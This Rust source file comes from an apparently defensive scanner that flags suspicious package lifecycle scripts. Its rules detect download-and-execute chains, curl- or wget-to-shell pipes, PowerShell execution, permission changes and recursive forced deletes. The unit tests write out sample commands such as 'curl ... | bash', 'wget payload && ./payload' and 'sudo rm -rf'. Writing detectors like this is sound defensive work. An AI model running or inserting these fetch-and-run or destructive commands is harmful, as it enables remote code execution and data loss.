use crate::models::{
    ExecutionCondition, RecommendedAction, RiskLevel, ScriptContext, SecurityGuidance, ThreatImpact,
};

use super::command::{self, Segment, Separator};

/// A single suspicious-command detection rule.
#[derive(Debug, Clone, Copy)]
#[allow(dead_code)]
pub struct SecurityRule {
    pub id: &'static str,
    pub risk_level: RiskLevel,
    pub reason: &'static str,
    pub impact: ThreatImpact,
    pub actions: &'static [RecommendedAction],
    /// Reported even for a hook that never runs, because legitimate packages
    /// have no use for the pattern. Other rules match ordinary build steps.
    pub always_reported: bool,
    pub matcher: fn(&[Segment]) -> bool,
}

impl SecurityRule {
    /// Explains the rule for a hook that runs under `condition`.
    pub fn guidance(&self, condition: ExecutionCondition) -> SecurityGuidance {
        SecurityGuidance {
            impact: self.impact,
            condition,
            actions: self.actions.to_vec(),
            incident: None,
        }
    }
}

const REMOTE_CODE_ACTIONS: &[RecommendedAction] = &[
    RecommendedAction::IgnoreScripts,
    RecommendedAction::InspectScript,
    RecommendedAction::ReviewLockfileDiff,
    RecommendedAction::VerifySafeVersion,
];
const LOCAL_CHANGE_ACTIONS: &[RecommendedAction] = &[
    RecommendedAction::InspectScript,
    RecommendedAction::IgnoreScripts,
];

/// Rules are ordered from the most specific/highest-impact pattern to the
/// broadest one. The first matching rule is the reported finding.
pub static SECURITY_RULES: &[SecurityRule] = &[
    SecurityRule {
        id: "download-and-execute",
        risk_level: RiskLevel::Critical,
        reason: "A download command is chained to local executable code.",
        impact: ThreatImpact::RemoteCodeExecution,
        actions: REMOTE_CODE_ACTIONS,
        always_reported: true,
        matcher: matches_download_and_execute,
    },
    SecurityRule {
        id: "remote-script-pipe",
        risk_level: RiskLevel::High,
        reason: "Remote content is piped directly to a shell without verification.",
        impact: ThreatImpact::RemoteCodeExecution,
        actions: REMOTE_CODE_ACTIONS,
        always_reported: true,
        matcher: matches_remote_script_pipe,
    },
    SecurityRule {
        id: "powershell-execution",
        risk_level: RiskLevel::High,
        reason: "PowerShell or a dynamic PowerShell expression can execute untrusted code.",
        impact: ThreatImpact::RemoteCodeExecution,
        actions: REMOTE_CODE_ACTIONS,
        always_reported: true,
        matcher: matches_powershell_execution,
    },
    SecurityRule {
        id: "permission-modification",
        risk_level: RiskLevel::Medium,
        reason: "The script changes file ownership or executable permissions.",
        impact: ThreatImpact::PermissionChange,
        actions: LOCAL_CHANGE_ACTIONS,
        always_reported: false,
        matcher: matches_permission_modification,
    },
    SecurityRule {
        id: "destructive-delete",
        risk_level: RiskLevel::High,
        reason: "The script recursively and forcibly deletes files.",
        impact: ThreatImpact::FileDeletion,
        actions: LOCAL_CHANGE_ACTIONS,
        always_reported: false,
        matcher: matches_destructive_delete,
    },
];

pub fn find(command: &str) -> Option<&'static SecurityRule> {
    matching(command, false)
}

/// Finds the rule to report for a lifecycle hook. A publish-only hook of an
/// installed package never runs, so cleaning its own build output is no risk.
pub fn find_in_context(command: &str, context: ScriptContext) -> Option<&'static SecurityRule> {
    matching(command, context.is_dormant())
}

fn matching(command: &str, dormant: bool) -> Option<&'static SecurityRule> {
    let segments = command::parse(command);

    SECURITY_RULES
        .iter()
        .filter(|rule| rule.always_reported || !dormant)
        .find(|rule| (rule.matcher)(&segments))
}

fn matches_download_and_execute(segments: &[Segment]) -> bool {
    segments
        .iter()
        .enumerate()
        .any(|(download_index, download)| {
            if !is_download_command(download) {
                return false;
            }

            for segment in segments.iter().skip(download_index + 1) {
                match segment.preceding {
                    Some(Separator::And | Separator::Or | Separator::Sequence) => {
                        if is_executable_command(segment) {
                            return true;
                        }
                    }
                    Some(Separator::Pipe) | None => break,
                }
            }

            false
        })
}

fn matches_remote_script_pipe(segments: &[Segment]) -> bool {
    segments.windows(2).any(|pair| {
        let [download, shell] = pair else {
            return false;
        };

        shell.preceding == Some(Separator::Pipe)
            && is_download_command(download)
            && is_shell_command(shell)
    })
}

fn matches_powershell_execution(segments: &[Segment]) -> bool {
    segments.iter().any(|segment| {
        is_powershell_command(segment)
            || matches!(
                command::executable(&segment.tokens),
                Some("invoke-webrequest" | "iex" | "invoke-expression")
            )
    })
}

fn matches_permission_modification(segments: &[Segment]) -> bool {
    segments.iter().any(|segment| {
        let Some(executable) = command::executable(&segment.tokens) else {
            return false;
        };

        if executable == "chown" {
            return true;
        }

        executable == "chmod"
            && segment.tokens.iter().skip(1).any(|token| {
                token == "+x" || token.ends_with("+x") || token == "777" || token == "0777"
            })
    })
}

fn matches_destructive_delete(segments: &[Segment]) -> bool {
    segments.iter().any(|segment| {
        if command::executable(&segment.tokens) != Some("rm") {
            return false;
        }

        let mut recursive = false;
        let mut force = false;

        for argument in command::arguments(&segment.tokens) {
            match argument.as_str() {
                "-r" | "--recursive" => recursive = true,
                "-f" | "--force" => force = true,
                argument if argument.starts_with('-') && !argument.starts_with("--") => {
                    recursive |= argument[1..].contains('r');
                    force |= argument[1..].contains('f');
                }
                _ => {}
            }
        }

        recursive && force
    })
}

fn is_download_command(segment: &Segment) -> bool {
    matches!(command::executable(&segment.tokens), Some("curl" | "wget"))
}

fn is_shell_command(segment: &Segment) -> bool {
    matches!(
        command::executable(&segment.tokens),
        Some("bash" | "bash.exe" | "sh" | "sh.exe")
    )
}

fn is_executable_command(segment: &Segment) -> bool {
    is_shell_command(segment)
        || command::command_token(&segment.tokens)
            .is_some_and(|token| token.starts_with("./") || token.starts_with(".\\"))
}

fn is_powershell_command(segment: &Segment) -> bool {
    matches!(
        command::executable(&segment.tokens),
        Some("powershell" | "powershell.exe" | "pwsh" | "pwsh.exe")
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rules_match_specific_patterns() {
        assert_eq!(
            find("curl https://example.com/a.sh | bash").unwrap().id,
            "remote-script-pipe"
        );
        assert_eq!(
            find("wget payload && ./payload").unwrap().id,
            "download-and-execute"
        );
        assert_eq!(
            find("powershell -Command Invoke-WebRequest https://example.com")
                .unwrap()
                .id,
            "powershell-execution"
        );
        assert_eq!(
            find("chmod +x install.sh").unwrap().id,
            "permission-modification"
        );
    }

    #[test]
    fn every_rule_explains_its_impact_and_what_to_do() {
        for rule in SECURITY_RULES {
            let guidance = rule.guidance(ExecutionCondition::DependencyInstall);

            assert_eq!(guidance.condition, ExecutionCondition::DependencyInstall);
            assert!(!guidance.actions.is_empty(), "{}", rule.id);
            assert!(
                guidance.actions.contains(&RecommendedAction::IgnoreScripts),
                "{}",
                rule.id
            );
            // Remote code is never excused by the place it was found in.
            assert_eq!(
                rule.always_reported,
                rule.impact == ThreatImpact::RemoteCodeExecution,
                "{}",
                rule.id
            );
        }
        assert_eq!(
            find("rm -rf dist").unwrap().impact,
            ThreatImpact::FileDeletion
        );
        assert_eq!(
            find("chmod +x run.sh").unwrap().impact,
            ThreatImpact::PermissionChange
        );
    }

    #[test]
    fn rules_ignore_normal_lifecycle_commands() {
        assert!(find("node scripts/build.js").is_none());
        assert!(find("echo 'curl https://example.com | bash'").is_none());
        assert!(find("echo invoke-webrequest").is_none());
        assert!(find("echo iex").is_none());
    }

    #[test]
    fn rules_scan_the_full_download_chain() {
        assert_eq!(
            find("wget -O payload URL && chmod +x payload && ./payload")
                .unwrap()
                .id,
            "download-and-execute"
        );
        assert_eq!(
            find("sudo rm -rf /tmp/example").unwrap().id,
            "destructive-delete"
        );
    }

    #[test]
    fn rules_cover_remote_shell_variants() {
        for command in [
            "curl URL | bash",
            "curl URL | sh",
            "wget URL | bash",
            "wget URL | sh",
        ] {
            assert_eq!(find(command).unwrap().id, "remote-script-pipe", "{command}");
        }
    }

    #[test]
    fn powershell_keywords_in_arguments_are_not_execution_context() {
        for command in ["echo invoke-webrequest", "echo iex", "node -e iex"] {
            assert!(find(command).is_none(), "{command}");
        }
    }
}
